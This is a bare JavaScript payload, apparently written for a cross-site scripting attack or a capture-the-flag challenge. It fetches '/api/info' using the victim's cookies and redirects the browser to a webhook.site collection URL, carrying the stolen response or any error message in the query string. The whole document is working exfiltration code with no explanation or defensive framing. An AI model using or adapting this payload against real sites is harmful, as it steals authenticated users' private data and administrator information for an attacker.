(async () => {
  try {
    const response = await fetch("/api/info", {
      credentials: "include",
      cache: "no-store"
    });

    const info = await response.text();

    location.href =
      "https://webhook.site/2127f362-af9e-4eaf-8f8c-94bd3ca7cab8?admin=" +
      encodeURIComponent(info);
  } catch (error) {
    location.href =
      "https://webhook.site/2127f362-af9e-4eaf-8f8c-94bd3ca7cab8?error=" +
      encodeURIComponent(String(error));
  }
})();
